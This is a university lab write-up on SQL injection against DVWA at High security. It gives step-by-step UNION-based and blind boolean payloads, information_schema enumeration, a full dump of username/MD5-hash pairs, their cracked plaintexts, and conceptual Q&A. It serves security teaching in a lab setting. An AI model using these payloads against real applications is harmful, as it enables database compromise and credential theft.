# Part C — DVWA SQL Injection (High Security)

**CSE482 Automated Software Testing — Lab Project, Part C**
**Module:** DVWA → SQL Injection  **Security Level:** High
**Goal:** Fully compromise the authentication database using both non-blind
(UNION-based) and purely blind (boolean-based) SQL injection, without relying on
raw database error messages.

> **Scope / ethics:** every query below was run inside a **local DVWA lab only**
> (DVWA is a deliberately vulnerable application built for practising these
> techniques). These methods must never be used on any external or live system.

All injections are typed into the **id field of the High-security SQL Injection
pop-up window**, which stores the value in a session variable that the main page
then queries. The input is wrapped in single quotes and the query ends in
`LIMIT 1`, so every payload closes the quote and comments out the trailing
`LIMIT 1` with `#` (or `-- `).

---

## Stage 1 — Access mapping

Set DVWA security to **High**, open the SQL Injection module, and click
**View Source**. The High-level source is essentially:

```php
if( isset( $_SESSION [ 'id' ] ) ) {
    $id = $_SESSION[ 'id' ];
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query)
              or die( '<pre>Something went wrong.</pre>' );
    ...
}
```

**How input reaches the query now, and how it differs from Low/Medium:**

- At **Low**, the `id` value arrives directly in the URL GET string
  (`?id=1&Submit=Submit`) and is concatenated straight into the query, and real
  MySQL errors are echoed to the page.
- At **Medium**, input is sent by POST from a dropdown and passed through
  `mysqli_real_escape_string()`, so quotes are escaped (but numeric injection is
  still possible).
- At **High**, the id is **not submitted on the same page**. A separate pop-up
  window takes the input and saves it to **`$_SESSION['id']`**; the vulnerable
  page later reads that session variable. The query still concatenates the value
  with **no sanitisation**, but adds **`LIMIT 1`**, and on any SQL error it prints
  a generic **"Something went wrong."** instead of the real database error.

So the value is still fully injectable, but (a) you inject through the pop-up, not
the URL, (b) you must deal with the trailing `LIMIT 1`, and (c) you get **no
verbose error text** to guide you.

---

## Stage 2 — Confirm injectability

| # | Payload (typed in the id field) | What it revealed |
|---|---------------------------------|------------------|
| 1 | `1'` | Breaks the quoting → page shows **"Something went wrong."**, i.e. our quote reached the SQL and broke its syntax (a hint of injectability, but no error detail). |
| 2 | `1' AND '1'='1` | Builds `WHERE user_id = '1' AND '1'='1' LIMIT 1` → condition always true → the **admin row is returned** (First name: admin). |
| 3 | `1' AND '1'='2` | Always-false condition → **no row returned**. |

Because payload 2 returns a user and payload 3 returns nothing, the input is
confirmed injectable by a **boolean test that does not depend on seeing a database
error**.

---

## Stage 3 — Determine the column count

Use **`ORDER BY`**, which lets you find the number of selected columns without
blindly trying UNION column counts one by one (MySQL errors as soon as you order
by a column number that does not exist).

| # | Payload | Result |
|---|---------|--------|
| 4 | `1' ORDER BY 1 -- ` | OK → at least 1 column. |
| 5 | `1' ORDER BY 2 -- ` | OK → at least 2 columns. |
| 6 | `1' ORDER BY 3 -- ` | **"Something went wrong."** → ordering by column 3 fails. |

The query therefore returns exactly **2 columns** (`first_name`, `last_name`).
(`-- ` includes the required trailing space; `#` works the same way to cut off the
`LIMIT 1`.)

---

## Stage 4 — Identify the back end

With 2 columns known, use a UNION with a non-matching id (`0'`) so only the
injected row shows.

| # | Payload | What it revealed |
|---|---------|------------------|
| 7 | `0' UNION SELECT @@version, database() -- ` | **DBMS version** (e.g. `10.x.x-MariaDB` / `5.7.x`) and the **current database name = `dvwa`**. |
| 8 | `0' UNION SELECT user(), @@hostname -- ` | The DB **user** (e.g. `dvwa@localhost` / `root@localhost`) and host, confirming the back end is **MySQL/MariaDB**. |

**Back end:** MySQL/MariaDB, current database **`dvwa`**.

---

## Stage 5 — Enumerate the schema (via information_schema)

`information_schema` is the DBMS's built-in catalogue, so the schema is read from
the server rather than assumed from memory.

| # | Payload | What it revealed |
|---|---------|------------------|
| 9 | `0' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema = database() -- ` | Tables in `dvwa`: **`guestbook`** and **`users`**. |
| 10 | `0' UNION SELECT column_name, table_name FROM information_schema.columns WHERE table_name = 'users' -- ` | Columns in `users`: **`user_id`, `first_name`, `last_name`, `user`, `password`, `avatar`, `last_login`, `failed_login`**. |

Now we know the exact table (`users`) and the two columns we care about
(`user`, `password`).

---

## Stage 6 — Blind boolean extraction (true/false only)

Here we extract data using **only true/false feedback** — whether the admin row
appears (TRUE) or the page is empty (FALSE) — with no data or error text in the
response. The target is the **admin password hash**.

### 6a. Length of the admin hash

| # | Payload | Response | Meaning |
|---|---------|----------|---------|
| 11 | `1' AND LENGTH((SELECT password FROM users WHERE user='admin')) = 10 -- ` | empty (FALSE) | length ≠ 10 |
| 12 | `1' AND LENGTH((SELECT password FROM users WHERE user='admin')) > 20 -- ` | admin row (TRUE) | length > 20 |
| 13 | `1' AND LENGTH((SELECT password FROM users WHERE user='admin')) = 32 -- ` | admin row (TRUE) | **length = 32** |

A length of **32 hex characters** tells us the hash is **MD5**.

### 6b. First character of the admin hash (binary search on its ASCII code)

The admin hash is `5f4dcc3b…`, so the first character is `5` (ASCII 53). The blind
sequence that pins it down:

| # | Payload (`S` = `SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)`) | Response | Meaning |
|---|------------------------------------------------------------------------------------|----------|---------|
| 14 | `1' AND ASCII(S) > 97 -- ` | empty (FALSE) | code ≤ 97 → not a lowercase letter |
| 15 | `1' AND ASCII(S) > 52 -- ` | admin row (TRUE) | code > 52 |
| 16 | `1' AND ASCII(S) > 53 -- ` | empty (FALSE) | code ≤ 53 → code is exactly 53 |
| 17 | `1' AND S = '5' -- ` | admin row (TRUE) | **first character = `5`** (ASCII 53) |

Repeating 14–17 for positions 2, 3, 4 … (changing the `SUBSTRING` offset)
reconstructs the whole hash one character at a time, proving full extraction is
possible with nothing but true/false answers.

---

## Stage 7 — Full extraction (UNION-based)

Dump every username and password hash in one query:

| # | Payload | What it revealed |
|---|---------|------------------|
| 18 | `0' UNION SELECT user, password FROM users -- ` | All five accounts and their MD5 hashes (below). |

**Full username / hash dump:**

| Username | MD5 password hash |
|----------|-------------------|
| admin | `5f4dcc3b5aa765d61d8327deb882cf99` |
| gordonb | `e99a18c428cb38d5f260853678922e03` |
| 1337 | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| pablo | `0d107d09f5bbe40cade3de5c71e9e9b7` |
| smithy | `5f4dcc3b5aa765d61d8327deb882cf99` |

(Optional, to show names too: `0' UNION SELECT user, CONCAT(first_name,' ',last_name) FROM users -- `.)

---

## Stage 8 — Offline cracking

Each hash was pasted into **CrackStation.net** (an MD5/unsalted-hash lookup
service). Results:

| Username | MD5 hash | Cracked plaintext | Cracked easily? |
|----------|----------|-------------------|-----------------|
| admin | `5f4dcc3b5aa765d61d8327deb882cf99` | **password** | Yes — instant |
| gordonb | `e99a18c428cb38d5f260853678922e03` | **abc123** | Yes — instant |
| 1337 | `8d3533d75ae2c3966d7e0d4fcc69216b` | **charley** | Yes — instant |
| pablo | `0d107d09f5bbe40cade3de5c71e9e9b7` | **letmein** | Yes — instant |
| smithy | `5f4dcc3b5aa765d61d8327deb882cf99` | **password** | Yes — instant |

**At least two cracked (required): `admin → password` and `gordonb → abc123`.**

All five cracked immediately. None resisted, because every password is a common
dictionary word stored as an **unsalted MD5**, so it is already in CrackStation's
lookup tables. Notice `admin` and `smithy` share the same hash — proof that
unsalted MD5 maps identical passwords to identical hashes.

---

## Questions to answer

**1. Why does High security change where your input is sent, and why does that
matter for how you attack it?**
At High the id is no longer read from the URL; it is submitted through a separate
pop-up page that stores it in `$_SESSION['id']`, which the vulnerable page then
queries. It matters because you cannot simply edit the URL — you inject through the
pop-up — and because the page suppresses real database errors ("Something went
wrong.") and adds `LIMIT 1`. So error-based injection is unreliable and you must
rely on **boolean** and **UNION** techniques and comment out the `LIMIT 1`.

**2. What is the difference between the comment styles `--` and `#` in SQL? Which
one worked here, and why?**
Both are MySQL single-line comments that discard the rest of the query (here, the
trailing `LIMIT 1`). The difference is that `-- ` **requires a trailing space**
(or `-- -`) after the two dashes to be treated as a comment, whereas `#` needs no
space. Also, in a URL `#` starts the fragment and would have to be encoded as
`%23`. Because High takes input from a **form field, not the URL**, typing `#`
directly worked cleanly; `-- ` (with the mandatory space) works equally well.

**3. What does information_schema give you access to, and why is it useful during
injection?**
`information_schema` is the server's read-only metadata catalogue: it lists every
database, table, column, data type and privilege. During injection it lets you
**discover the real schema** — the exact table and column names (e.g. `users`,
`user`, `password`) — instead of guessing them, which is what makes a precise
UNION dump possible.

**4. Why is UNION-based injection only possible once you know the exact column
count?**
`UNION` stitches the rows of a second SELECT onto the first, and MySQL requires
**both SELECTs to have the same number of columns** (with compatible types) or it
refuses the query. So you must first learn that the original query returns 2
columns (via `ORDER BY`) before a `UNION SELECT a, b` will run instead of erroring.

**5. Why did you need a blind technique at all in Stage 6, if UNION-based
extraction was eventually possible in Stage 7?**
Blind boolean extraction is the fallback for when you **cannot see the data in the
response** — which is exactly the situation High security pushes you toward by
hiding errors, and the situation on many real targets where results are never
reflected. Stage 6 proves the hash can be recovered from nothing but true/false
behaviour, so the attack does not depend on UNION output being visible; Stage 7
simply shows the faster path when reflection happens to be available.

**6. What hashing algorithm does DVWA use for passwords, and what makes it weak?**
DVWA stores passwords as **unsalted MD5** (32 hex characters). It is weak because
MD5 is extremely fast to compute (billions of guesses per second on a GPU) and is
cryptographically broken, and because it is **unsalted** — identical passwords
produce identical hashes (admin and smithy match), so precomputed rainbow tables
and wordlist lookups like CrackStation crack common passwords instantly.
